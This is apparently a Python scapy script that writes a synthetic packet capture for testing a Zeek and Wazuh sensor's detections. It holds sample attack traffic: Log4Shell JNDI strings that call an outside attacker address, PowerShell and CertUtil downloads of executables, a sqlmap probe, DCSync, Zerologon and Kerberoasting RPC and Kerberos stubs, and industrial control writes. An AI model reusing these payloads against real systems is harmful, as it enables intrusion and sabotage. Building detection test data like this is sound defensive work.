#!/usr/bin/env python3
"""
Build a synthetic capture that exercises the sensor scripts and Wazuh rules.

Usage:  python3 gen-test-pcap.py OUTPUT.pcap

Internal hosts use 192.168.10.0/24. Zeek treats documentation ranges
(TEST-NET) as private, so internet hosts use public addresses: the attacker
and the malicious address and domain are taken from the UK Cyber Defence
indicator lists, so the intel sync is tested with real list entries. Nothing
here is sent anywhere: the script only writes a file.
"""
import struct
import sys
import uuid

from scapy.all import BOOTP, DHCP, DNS, DNSQR, DNSRR, ICMP, IP, TCP, UDP, Ether, Raw, wrpcap  # noqa: F401
from scapy.layers.snmp import SNMP, SNMPget, SNMPvarbind
from scapy.layers.tls.extensions import ServerName, TLS_Ext_ServerName
from scapy.layers.tls.handshake import TLSClientHello
from scapy.layers.tls.record import TLS
from scapy.asn1.asn1 import ASN1_OID

CLIENT = "192.168.10.50"
SERVER = "192.168.10.10"
RESOLVER = "192.168.10.2"
INTERNET = "52.84.0.10"                          # an ordinary internet server
PLC = "192.168.10.20"                            # a Modbus/TCP controller
ATTACKER = "45.141.233.34"                       # lists/hive/hive-attacker-ips
MALICIOUS_IP = "196.251.85.62"                   # lists/malicious-ioc/malicious-ip
MALICIOUS_DOMAIN = "instagram.archive.com.im"    # lists/malicious-ioc/malicious-domains

# Plant network: none of these hosts is in the ICS lists, so every write,
# command and change is from an unapproved host.
RTU = "192.168.10.21"                            # DNP3 outstation
BROKER = "192.168.10.22"                         # MQTT broker
ENG = "192.168.10.60"                            # workstation issuing commands
IOT = "192.168.10.70"                            # MQTT client
ROGUE_DHCP = "192.168.10.99"                     # not in ZEEK_DHCP_SERVERS
DC = "192.168.10.5"                              # the test's ZEEK_DOMAIN_CONTROLLERS
HMI = "192.168.10.61"                            # the test's ZEEK_ICS_MASTERS
BASTION = "192.168.10.11"                        # the test's ZEEK_APPROVED_INBOUND_HOSTS
REALM = "CORP.LOCAL"

packets = []
clock = [1764900000.0]


def mac_of(ip):
    """A fixed, locally administered MAC address for a test host."""
    return "02:00:" + ":".join(f"{int(o):02x}" for o in ip.split("."))


def emit(pkt, src_mac=None):
    """Add a frame. The Ethernet addresses are set here: left to scapy they
    would be taken from the interfaces and ARP table of the machine that
    generates the capture, and so differ from one run to the next."""
    clock[0] += 0.001
    ip = pkt[IP]
    broadcast = ip.dst == "255.255.255.255"
    frame = Ether(src=src_mac or mac_of(ip.src),
                  dst="ff:ff:ff:ff:ff:ff" if broadcast else mac_of(ip.dst)) / pkt
    frame.time = clock[0]
    packets.append(frame)


def tcp_session(src, sport, dst, dport, client_payloads=(), server_payloads=(), close=True):
    """A complete TCP session: handshake, alternating payloads, FIN close."""
    cseq, sseq = 1000, 5000
    emit(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="S", seq=cseq))
    emit(IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="SA", seq=sseq, ack=cseq + 1))
    cseq += 1
    sseq += 1
    emit(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="A", seq=cseq, ack=sseq))
    for i in range(max(len(client_payloads), len(server_payloads))):
        if i < len(client_payloads):
            data = client_payloads[i]
            emit(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="PA", seq=cseq, ack=sseq) / Raw(data))
            cseq += len(data)
            emit(IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="A", seq=sseq, ack=cseq))
        if i < len(server_payloads):
            data = server_payloads[i]
            emit(IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="PA", seq=sseq, ack=cseq) / Raw(data))
            sseq += len(data)
            emit(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="A", seq=cseq, ack=sseq))
    if close:
        emit(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="FA", seq=cseq, ack=sseq))
        emit(IP(src=dst, dst=src) / TCP(sport=dport, dport=sport, flags="FA", seq=sseq, ack=cseq + 1))
        emit(IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags="A", seq=cseq + 1, ack=sseq + 1))


def dns(qname, answer=None, qtype="A", rcode=0, sport=40000, src=CLIENT):
    q = IP(src=src, dst=RESOLVER) / UDP(sport=sport, dport=53) / DNS(id=sport & 0xFFFF, rd=1, qd=DNSQR(qname=qname, qtype=qtype))
    emit(q)
    an = DNSRR(rrname=qname, type=qtype, ttl=300, rdata=answer) if answer else None
    emit(IP(src=RESOLVER, dst=src) / UDP(sport=53, dport=sport) /
         DNS(id=sport & 0xFFFF, qr=1, rd=1, ra=1, rcode=rcode, qd=DNSQR(qname=qname, qtype=qtype), an=an))


# ------------------------------------------------------------ protocols --
def modbus(tid, unit, pdu):
    """A Modbus TCP frame: MBAP header and PDU."""
    return struct.pack(">HHHB", tid, 0, len(pdu) + 1, unit) + pdu


def dnp3_crc(data):
    crc = 0
    for b in data:
        crc ^= b
        for _ in range(8):
            crc = (crc >> 1) ^ 0xA6BC if crc & 1 else crc >> 1
    return struct.pack("<H", ~crc & 0xFFFF)


def dnp3(ctrl, dest, src, user_data):
    """A DNP3 link-layer frame carrying transport and application data."""
    header = struct.pack("<BBBBHH", 0x05, 0x64, 5 + len(user_data), ctrl, dest, src)
    frame = header + dnp3_crc(header)
    for i in range(0, len(user_data), 16):
        block = user_data[i:i + 16]
        frame += block + dnp3_crc(block)
    return frame


def dnp3_request(seq, fc, objects=b""):
    return dnp3(0xC4, 10, 1, bytes([0xC0 | seq, 0xC0 | seq, fc]) + objects)


def dnp3_response(seq, iin, objects=b""):
    return dnp3(0x44, 1, 10, bytes([0xC0 | seq, 0xC0 | seq, 0x81]) + struct.pack(">H", iin) + objects)


def mqtt_string(s):
    return struct.pack(">H", len(s)) + s


def ber(tag, body):
    """A BER/DER element, with the long form of the length where needed."""
    if len(body) < 0x80:
        return bytes([tag, len(body)]) + body
    size = len(body).to_bytes((len(body).bit_length() + 7) // 8, "big")
    return bytes([tag, 0x80 | len(size)]) + size + body


# Kerberos 5 (RFC 4120), built by hand so that the capture does not depend
# on which Kerberos classes the installed scapy has. Only what Zeek reads is
# filled in: no message here would be accepted by a KDC.
def krb_int(n):
    return ber(0x02, n.to_bytes(n.bit_length() // 8 + 1, "big"))


def krb_field(number, value):
    return ber(0xa0 + number, value)


def krb_string(text):
    return ber(0x1b, text.encode())


def krb_name(name_type, *parts):
    return ber(0x30, krb_field(0, krb_int(name_type)) +
               krb_field(1, ber(0x30, b"".join(krb_string(p) for p in parts))))


KRB_TIME = ber(0x18, b"20370913024805Z")


def krb_request(msg_type, client, service, nonce):
    """An AS-REQ (10) or a TGS-REQ (12) for a service, by a client if given."""
    body = krb_field(0, ber(0x03, b"\x00\x40\x81\x00\x10"))
    if client:
        body += krb_field(1, krb_name(1, client))
    body += krb_field(2, krb_string(REALM)) + krb_field(3, krb_name(2, *service)) + krb_field(5, KRB_TIME) + \
        krb_field(7, krb_int(nonce)) + krb_field(8, ber(0x30, krb_int(18) + krb_int(17) + krb_int(23)))
    return ber(0x60 + msg_type, ber(0x30, krb_field(1, krb_int(5)) + krb_field(2, krb_int(msg_type)) +
                                    krb_field(4, ber(0x30, body))))


def krb_error(code, service):
    """A KRB-ERROR from the KDC."""
    return ber(0x7e, ber(0x30, krb_field(0, krb_int(5)) + krb_field(1, krb_int(30)) + krb_field(4, KRB_TIME) +
                         krb_field(5, krb_int(1234)) + krb_field(6, krb_int(code)) +
                         krb_field(9, krb_string(REALM)) + krb_field(10, krb_name(2, *service))))


def krb_tgs_rep(client, service, etype):
    """A TGS-REP whose ticket is encrypted with the given type (23 is RC4)."""
    def encrypted(kind):
        return ber(0x30, krb_field(0, krb_int(kind)) + krb_field(1, krb_int(2)) + krb_field(2, ber(0x04, b"\x5a" * 64)))
    ticket = ber(0x61, ber(0x30, krb_field(0, krb_int(5)) + krb_field(1, krb_string(REALM)) +
                           krb_field(2, krb_name(2, *service)) + krb_field(3, encrypted(etype))))
    return ber(0x6d, ber(0x30, krb_field(0, krb_int(5)) + krb_field(1, krb_int(13)) + krb_field(3, krb_string(REALM)) +
                         krb_field(4, krb_name(1, client)) + krb_field(5, ticket) + krb_field(6, encrypted(18))))


def kerberos(src, sport, request, reply):
    """One Kerberos exchange with the domain controller over TCP."""
    tcp_session(src, sport, DC, 88,
                client_payloads=[struct.pack(">I", len(request)) + request],
                server_payloads=[struct.pack(">I", len(reply)) + reply])


def dcerpc(ptype, call_id, body):
    """A connection-oriented DCE/RPC PDU (little-endian, single fragment)."""
    return struct.pack("<BBBB4sHHI", 5, 0, ptype, 0x03, b"\x10\x00\x00\x00", 16 + len(body), 0, call_id) + body


NDR = uuid.UUID("8a885d04-1ceb-11c9-9fe8-08002b104860").bytes_le + struct.pack("<I", 2)


def dcerpc_call(src, sport, dst, interface, version, opnum):
    """Bind to an RPC interface and call one operation, with the server's replies."""
    bind = struct.pack("<HHIBBH", 4280, 4280, 0, 1, 0, 0) + struct.pack("<HBB", 0, 1, 0) + \
        uuid.UUID(interface).bytes_le + struct.pack("<HH", version, 0) + NDR
    sec_addr = b"135\x00"
    ack = struct.pack("<HHIH", 4280, 4280, 0x1234, len(sec_addr)) + sec_addr
    ack += b"\x00" * ((4 - (len(ack) % 4)) % 4)
    ack += struct.pack("<BBHHH", 1, 0, 0, 0, 0) + NDR
    request = struct.pack("<IHH", 16, 0, opnum) + b"\x00" * 16
    response = struct.pack("<IHBB", 4, 0, 0, 0) + b"\x00" * 4
    tcp_session(src, sport, dst, 135,
                client_payloads=[dcerpc(11, 1, bind), dcerpc(0, 2, request)],
                server_payloads=[dcerpc(12, 1, ack), dcerpc(2, 2, response)])


def smb1(command, flags, body):
    header = b"\xffSMB" + struct.pack("<BIBHH8sHHHHH", command, 0, flags, 0x0001, 0, b"\x00" * 8, 0, 0xFFFF, 0xFEFF, 0, 1)
    msg = header + body
    return struct.pack(">I", len(msg)) + msg


def main(out):
    # --- DNS: ordinary answers, a long tunnelling-style name, NXDOMAIN burst,
    # --- many distinct subdomains (UKCD::DNS_Tunnelling) and an intel domain.
    dns("www.example.com", "93.184.215.14", sport=40001)
    dns("a" * 60 + "." + "b" * 60 + ".tunnel-test.example", "192.0.2.1", sport=40002)
    for i in range(60):
        dns(f"qx{i:03d}kdj{i * 7:04d}.example.net", rcode=3, sport=41000 + i)
    for i in range(200):
        dns(f"{i:04x}deadbeef{i * 13:06x}.exfil-test.example", "192.0.2.9", qtype="A", sport=42000 + i)
    dns(MALICIOUS_DOMAIN, MALICIOUS_IP, sport=40003)

    # --- Port scan: one internal host refuses 30 ports (REJ).
    for p in range(20, 50):
        emit(IP(src=ATTACKER, dst=SERVER) / TCP(sport=50000 + p, dport=p, flags="S", seq=1))
        emit(IP(src=SERVER, dst=ATTACKER) / TCP(sport=p, dport=50000 + p, flags="RA", seq=0, ack=2))

    # --- Inbound SSH from the internet to the site's bastion, which the
    # --- sensor is told is an approved target (site roles).
    tcp_session(INTERNET, 51700, BASTION, 22,
                client_payloads=[b"SSH-2.0-OpenSSH_9.6\r\n"], server_payloads=[b"SSH-2.0-OpenSSH_9.6\r\n"])

    # --- Inbound RDP from the internet that the server accepted.
    tcp_session(ATTACKER, 51515, SERVER, 3389,
                client_payloads=[b"\x03\x00\x00\x13\x0e\xe0\x00\x00\x00\x00\x00\x01\x00\x08\x00\x03\x00\x00\x00"],
                server_payloads=[b"\x03\x00\x00\x13\x0e\xd0\x00\x00\x12\x34\x00\x02\x00\x08\x00\x01\x00\x00\x00"])

    # --- Outbound SMB to the internet.
    tcp_session(CLIENT, 51000, INTERNET, 445, client_payloads=[b"\x00\x00\x00\x2f\xffSMB"], server_payloads=[b"\x00\x00\x00\x04\x00\x00\x00\x00"])

    # --- Connection to the intel address.
    tcp_session(CLIENT, 51001, MALICIOUS_IP, 8443, client_payloads=[b"hello"], server_payloads=[b"world"])

    # --- HTTP: PowerShell downloading an EXE by IP address, with basic auth.
    exe = b"MZ\x90\x00" + b"\x00" * 60 + b"This program cannot be run in DOS mode." + b"\x00" * 200
    req = (b"GET /payload/update.exe HTTP/1.1\r\nHost: " + INTERNET.encode() + b"\r\n"
           b"User-Agent: Mozilla/5.0 (Windows NT; Windows NT 10.0; en-GB) WindowsPowerShell/5.1.19041.1\r\n"
           b"Authorization: Basic YWRtaW46cGFzc3dvcmQ=\r\n\r\n")
    resp = (b"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: "
            + str(len(exe)).encode() + b"\r\n\r\n" + exe)
    tcp_session(CLIENT, 52000, INTERNET, 80, client_payloads=[req], server_payloads=[resp])

    # --- HTTP: Log4Shell probes from the internet, in the URL and in the User-Agent.
    req = (b"GET /?x=${jndi:ldap://45.141.233.34:1389/a} HTTP/1.1\r\nHost: www.victim.example\r\n"
           b"User-Agent: Mozilla/5.0\r\n\r\n")
    tcp_session(ATTACKER, 52001, SERVER, 80, client_payloads=[req], server_payloads=[b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\n\r\n"])
    req = (b"GET / HTTP/1.1\r\nHost: www.victim.example\r\n"
           b"User-Agent: ${jndi:ldap://45.141.233.34:1389/a}\r\n\r\n")
    tcp_session(ATTACKER, 52002, SERVER, 80, client_payloads=[req], server_payloads=[b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\n\r\n"])

    # --- TLS client hello to a DNS-over-HTTPS provider.
    hello = TLS(msg=[TLSClientHello(ext=[TLS_Ext_ServerName(servernames=[ServerName(servername=b"dns.google")])])])
    tcp_session(CLIENT, 53000, INTERNET, 443, client_payloads=[bytes(hello)], server_payloads=[])

    # --- FTP login in cleartext.
    tcp_session(CLIENT, 54000, SERVER, 21,
                client_payloads=[b"USER backup\r\n", b"PASS Secret123\r\n", b"QUIT\r\n"],
                server_payloads=[b"220 ready\r\n", b"331 password please\r\n", b"230 logged in\r\n", b"221 bye\r\n"])

    # --- SNMP with the default community string.
    pdu = SNMP(community="public", PDU=SNMPget(varbindlist=[SNMPvarbind(oid=ASN1_OID("1.3.6.1.2.1.1.1.0"))]))
    emit(IP(src=CLIENT, dst=SERVER) / UDP(sport=55000, dport=161) / pdu)
    emit(IP(src=SERVER, dst=CLIENT) / UDP(sport=161, dport=55000) /
         SNMP(community="public", PDU=SNMPget(varbindlist=[SNMPvarbind(oid=ASN1_OID("1.3.6.1.2.1.1.1.0"))])))

    # --- Modbus/TCP: an internal host that is not an approved ICS host writes a
    # --- holding register and tries an unsupported function (exception), and
    # --- an internet host reads the device identification.
    tcp_session(CLIENT, 56000, PLC, 502,
                client_payloads=[bytes.fromhex("0001000000060106000100ff"),
                                 bytes.fromhex("0002000000020141")],
                server_payloads=[bytes.fromhex("0001000000060106000100ff"),
                                 bytes.fromhex("00020000000301c101")])
    tcp_session(ATTACKER, 56001, PLC, 502,
                client_payloads=[bytes.fromhex("000300000005012b0e0100")],
                server_payloads=[bytes.fromhex("00030000000301ab01")])
    # --- Industrial control systems --------------------------------------
    # Modbus: a read (the plant's polling, never reported), a register write,
    # a device identification request and a request for a function the PLC
    # does not support, then a diagnostics request forcing it to listen only.
    tcp_session(ENG, 57000, PLC, 502,
                client_payloads=[modbus(1, 1, b"\x03\x00\x64\x00\x02"),
                                 modbus(2, 1, b"\x06\x00\x64\x05\xdc"),
                                 modbus(3, 1, b"\x2b\x0e\x01\x00"),
                                 modbus(4, 1, b"\x41")],
                server_payloads=[modbus(1, 1, b"\x03\x04\x00\x01\x00\x02"),
                                 modbus(2, 1, b"\x06\x00\x64\x05\xdc"),
                                 modbus(3, 1, b"\x2b\x0e\x01\x01\x00\x00\x01\x00\x04ACME"),
                                 modbus(4, 1, b"\xc1\x01")])
    tcp_session(ENG, 57001, PLC, 502, client_payloads=[modbus(5, 1, b"\x08\x00\x04\x00\x00")])
    # The same kind of write from the site's HMI, which the sensor is told is
    # a master (site roles): the record must say so.
    tcp_session(HMI, 57020, PLC, 502,
                client_payloads=[modbus(7, 1, b"\x06\x00\x65\x00\x01")],
                server_payloads=[modbus(7, 1, b"\x06\x00\x65\x00\x01")])
    # Modbus write from the internet, and to the internet.
    tcp_session(ATTACKER, 57002, PLC, 502,
                client_payloads=[modbus(6, 1, b"\x05\x00\x0a\xff\x00")],
                server_payloads=[modbus(6, 1, b"\x05\x00\x0a\xff\x00")])
    tcp_session(ENG, 57003, INTERNET, 502,
                client_payloads=[modbus(7, 1, b"\x06\x00\x01\x00\x01")],
                server_payloads=[modbus(7, 1, b"\x06\x00\x01\x00\x01")])

    # DNP3: a direct operate of a control relay output (latch on, index 3),
    # then a cold restart; the outstation reports that it restarted.
    crob = b"\x0c\x01\x28" + struct.pack("<HH", 1, 3) + struct.pack("<BBIIB", 0x03, 1, 0, 0, 0)
    tcp_session(ENG, 57010, RTU, 20000,
                client_payloads=[dnp3_request(1, 0x05, crob), dnp3_request(2, 0x0D)],
                server_payloads=[dnp3_response(1, 0x0000, crob), dnp3_response(2, 0x8000)])

    # MQTT: the broker refuses a sign-in.
    connect = b"\x00\x04MQTT\x04\xc2\x00\x3c" + mqtt_string(b"sensor-17") + mqtt_string(b"sensor") + mqtt_string(b"wrong")
    tcp_session(IOT, 57020, BROKER, 1883,
                client_payloads=[b"\x10" + bytes([len(connect)]) + connect],
                server_payloads=[b"\x20\x02\x00\x05"])

    # --- Remote access, tunnelling and file-sharing services -------------
    dns("relay-12ab34cd.net.anydesk.com", "52.84.0.20", sport=40010)
    dns("g.api.mega.co.nz", "52.84.0.21", sport=40011)
    hello = TLS(msg=[TLSClientHello(ext=[TLS_Ext_ServerName(servernames=[ServerName(servername=b"a1b2c3d4.ngrok-free.app")])])])
    tcp_session(CLIENT, 53001, INTERNET, 443, client_payloads=[bytes(hello)], server_payloads=[])

    # --- Cryptocurrency mining pool sign-in (Stratum).
    tcp_session(CLIENT, 56000, INTERNET, 3333,
                client_payloads=[b'{"id":1,"method":"mining.subscribe","params":["cpuminer/2.5.1"]}\n'],
                server_payloads=[b'{"id":1,"result":[[["mining.notify","ae6812eb"]],"08000002",4],"error":null}\n'])

    # --- SSH to the internet on port 443: a tunnel.
    tcp_session(CLIENT, 56001, INTERNET, 443,
                client_payloads=[b"SSH-2.0-OpenSSH_9.6\r\n"],
                server_payloads=[b"SSH-2.0-OpenSSH_9.2p1 Debian-2\r\n"])

    # --- LDAP simple bind with a password, without TLS.
    bind = ber(0x02, b"\x03") + ber(0x04, b"cn=svc_backup,dc=corp,dc=local") + ber(0x80, b"Summer2026!")
    bind_resp = ber(0x0a, b"\x00") + ber(0x04, b"") + ber(0x04, b"")
    tcp_session(CLIENT, 56002, SERVER, 389,
                client_payloads=[ber(0x30, ber(0x02, b"\x01") + ber(0x60, bind))],
                server_payloads=[ber(0x30, ber(0x02, b"\x01") + ber(0x61, bind_resp))])

    # --- SMB version 1 accepted by a server.
    negotiate = b"\x00" + struct.pack("<H", 12) + b"\x02NT LM 0.12\x00"
    words = struct.pack("<HBHHIIIIQHB", 0, 0x03, 50, 1, 16644, 65536, 0, 0x0000E3FD, 0, 0, 8)
    data = b"\x11\x22\x33\x44\x55\x66\x77\x88" + b"WORKGROUP\x00"
    tcp_session(CLIENT, 56003, SERVER, 445,
                client_payloads=[smb1(0x72, 0x18, negotiate)],
                server_payloads=[smb1(0x72, 0x98, b"\x11" + words + struct.pack("<H", len(data)) + data)])

    # --- RPC: DCSync, a registry hive dump and PetitPotam.
    dcerpc_call(CLIENT, 56010, SERVER, "e3514235-4b06-11d1-ab04-00c04fc2dcd2", 4, 3)    # drsuapi DRSGetNCChanges
    dcerpc_call(CLIENT, 56011, SERVER, "338cd001-2244-31f1-aaaa-900038001003", 1, 0x14)  # winreg BaseRegSaveKey
    dcerpc_call(CLIENT, 56012, SERVER, "c681d488-d850-11d0-8c52-00c04fd90f7e", 1, 0)     # efsrpc EfsRpcOpenFileRaw

    # --- RPC: remote execution (a service, a scheduled task, WMI), coerced
    # --- authentication (ShadowCoerce, and PrinterBug against the domain
    # --- controller) and a printer driver installed remotely (PrintNightmare).
    dcerpc_call(CLIENT, 56013, SERVER, "367abb81-9844-35f1-ad32-98f038001003", 2, 0x0c)  # svcctl CreateServiceW
    dcerpc_call(CLIENT, 56014, SERVER, "86d35949-83c9-4044-b424-db363231fd0c", 1, 1)     # SchRpcRegisterTask
    dcerpc_call(CLIENT, 56015, SERVER, "9556dc99-828c-11cf-a37e-00aa003240c7", 0, 0x18)  # IWbemServices ExecMethod
    dcerpc_call(CLIENT, 56016, SERVER, "a8e0653c-2744-4389-a61d-7373df8b2292", 1, 8)     # FSRVP IsPathSupported
    dcerpc_call(CLIENT, 56017, DC, "12345678-1234-abcd-ef00-0123456789ab", 1, 0x41)      # spoolss ...ChangeNotificationEx
    dcerpc_call(CLIENT, 56018, SERVER, "12345678-1234-abcd-ef00-0123456789ab", 1, 0x59)  # spoolss RpcAddPrinterDriverEx

    # --- Zerologon: a burst of Netlogon authentications against the
    # --- domain controller from one host.
    for i in range(24):
        dcerpc_call(CLIENT, 56100 + i, DC, "12345678-1234-abcd-ef00-01234567cffb", 1, 0x1a)  # NetrServerAuthenticate3

    # --- Kerberos against the domain controller: a password sprayed over
    # --- real accounts (pre-authentication fails), account names guessed
    # --- (unknown principals), a sign-in to a locked-out account, and
    # --- Kerberoasting (service tickets asked for with RC4 encryption).
    krbtgt = ("krbtgt", REALM)
    for i in range(24):
        kerberos(CLIENT, 56200 + i, krb_request(10, f"user{i:02d}", krbtgt, 1000 + i), krb_error(24, krbtgt))
    for i in range(24):
        kerberos(CLIENT, 56300 + i, krb_request(10, f"guess{i:02d}", krbtgt, 2000 + i), krb_error(6, krbtgt))
    kerberos(CLIENT, 56400, krb_request(10, "j.leaver", krbtgt, 3000), krb_error(18, krbtgt))
    for i in range(12):
        spn = ("MSSQLSvc", f"sql{i:02d}.corp.local:1433")
        kerberos(CLIENT, 56500 + i, krb_request(12, None, spn, 4000 + i), krb_tgs_rep("svc_scan", spn, 23))

    # --- HTTP: vulnerability scanners from the internet and from inside,
    # --- certutil fetching a tool, and an executable named as a PDF.
    ok = b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n"
    tcp_session(ATTACKER, 52010, SERVER, 80,
                client_payloads=[b"GET /index.php?id=1%27 HTTP/1.1\r\nHost: www.victim.example\r\n"
                                 b"User-Agent: sqlmap/1.8.3#stable (https://sqlmap.org)\r\n\r\n"],
                server_payloads=[ok])
    tcp_session(CLIENT, 52011, SERVER, 80,
                client_payloads=[b"GET /admin/ HTTP/1.1\r\nHost: intranet.example\r\n"
                                 b"User-Agent: Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000001)\r\n\r\n"],
                server_payloads=[ok])
    tcp_session(CLIENT, 52012, INTERNET, 80,
                client_payloads=[b"GET /tools/nc.exe HTTP/1.1\r\nHost: tools.example-cdn.net\r\n"
                                 b"User-Agent: CertUtil URL Agent\r\n\r\n"],
                server_payloads=[b"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: "
                                 + str(len(exe)).encode() + b"\r\n\r\n" + exe])
    tcp_session(CLIENT, 52013, INTERNET, 80,
                client_payloads=[b"GET /d/7f3a HTTP/1.1\r\nHost: docs.example-share.net\r\n"
                                 b"User-Agent: Mozilla/5.0\r\n\r\n"],
                server_payloads=[b"HTTP/1.1 200 OK\r\nContent-Type: application/pdf\r\n"
                                 b"Content-Disposition: attachment; filename=\"invoice-2291.pdf\"\r\nContent-Length: "
                                 + str(len(exe)).encode() + b"\r\n\r\n" + exe])

    # --- RDP password guessing: twelve sessions from one internet host.
    for i in range(12):
        tcp_session(ATTACKER, 51600 + i, SERVER, 3389,
                    client_payloads=[b"\x03\x00\x00\x13\x0e\xe0\x00\x00\x00\x00\x00\x01\x00\x08\x00\x03\x00\x00\x00"],
                    server_payloads=[b"\x03\x00\x00\x13\x0e\xd0\x00\x00\x12\x34\x00\x02\x00\x08\x00\x01\x00\x00\x00"])

    # --- A DHCP offer from a host that is not a listed DHCP server.
    mac = bytes.fromhex("020000aabbcc")
    emit(IP(src="0.0.0.0", dst="255.255.255.255") / UDP(sport=68, dport=67) /
         BOOTP(op=1, xid=0x5a5a0001, chaddr=mac) / DHCP(options=[("message-type", "discover"), "end"]),
         src_mac="02:00:00:aa:bb:cc")
    emit(IP(src=ROGUE_DHCP, dst="255.255.255.255") / UDP(sport=67, dport=68) /
         BOOTP(op=2, xid=0x5a5a0001, yiaddr="192.168.10.150", siaddr=ROGUE_DHCP, chaddr=mac) /
         DHCP(options=[("message-type", "offer"), ("server_id", ROGUE_DHCP), ("subnet_mask", "255.255.255.0"), "end"]))

    # Advance the clock so SumStats epochs and the conn timeouts complete.
    clock[0] += 900
    emit(IP(src=CLIENT, dst=RESOLVER) / ICMP())

    # Tail guard. Replayed on to a live interface, the last frames of a
    # capture are sometimes never delivered (seen on GitHub's amd64 runners,
    # where the DHCP offer above, then the last frame but one, went missing
    # in about two runs in three). Nothing depends on these pings, so losing
    # the tail costs nothing.
    for seq in range(40):
        emit(IP(src=CLIENT, dst=SERVER) / ICMP(type=8, id=0x5a5a, seq=seq) / Raw(b"tail guard"))
        emit(IP(src=SERVER, dst=CLIENT) / ICMP(type=0, id=0x5a5a, seq=seq) / Raw(b"tail guard"))

    wrpcap(out, packets)


if __name__ == "__main__":
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    main(sys.argv[1])
